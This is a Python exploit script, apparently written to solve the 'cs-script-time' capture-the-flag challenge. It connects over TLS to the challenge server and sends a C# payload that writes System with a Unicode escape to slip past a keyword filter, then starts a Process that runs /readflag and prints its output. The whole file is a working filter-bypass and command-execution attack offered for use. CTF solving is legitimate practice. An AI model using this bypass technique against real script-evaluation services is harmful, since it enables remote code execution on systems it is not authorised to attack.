import socket
import ssl

def solve():
    target_ip = "acdlpku4v5fq3ahxdlvupl6haa-1337-cs-script-time.challenge.cscg.live"
    target_port = 443

    # Payload kết hợp các kỹ thuật bypass
    payload = """
    dynamic p = S\\u0079stem.Activator.CreateInstance(typeof(S\\u0079stem.Diagnostics.Process));
    p.StartInfo.FileName = "/readflag";
    p.StartInfo.UseShellExecute = false;
    p.StartInfo.RedirectStandardOutput = true;
    p.Start();
    return p.StandardOutput.ReadToEnd();
    $EOF
    """

    context = ssl.create_default_context()
    
    try:
        with socket.create_connection((target_ip, target_port)) as sock:
            with context.wrap_socket(sock, server_hostname=target_ip) as ssock:
                print(ssock.recv(1024).decode())
                print("[+] Sending payload...")
                ssock.sendall(payload.encode())
                
                response = b""
                while True:
                    data = ssock.recv(4096)
                    if not data: break
                    response += data
                    if b"Result:" in data or b"Error" in data:
                        break
                
                print("\n[!] Server Response:")
                print(response.decode())
    except Exception as e:
        print(f"[-] Error: {e}")

if __name__ == "__main__":
    solve()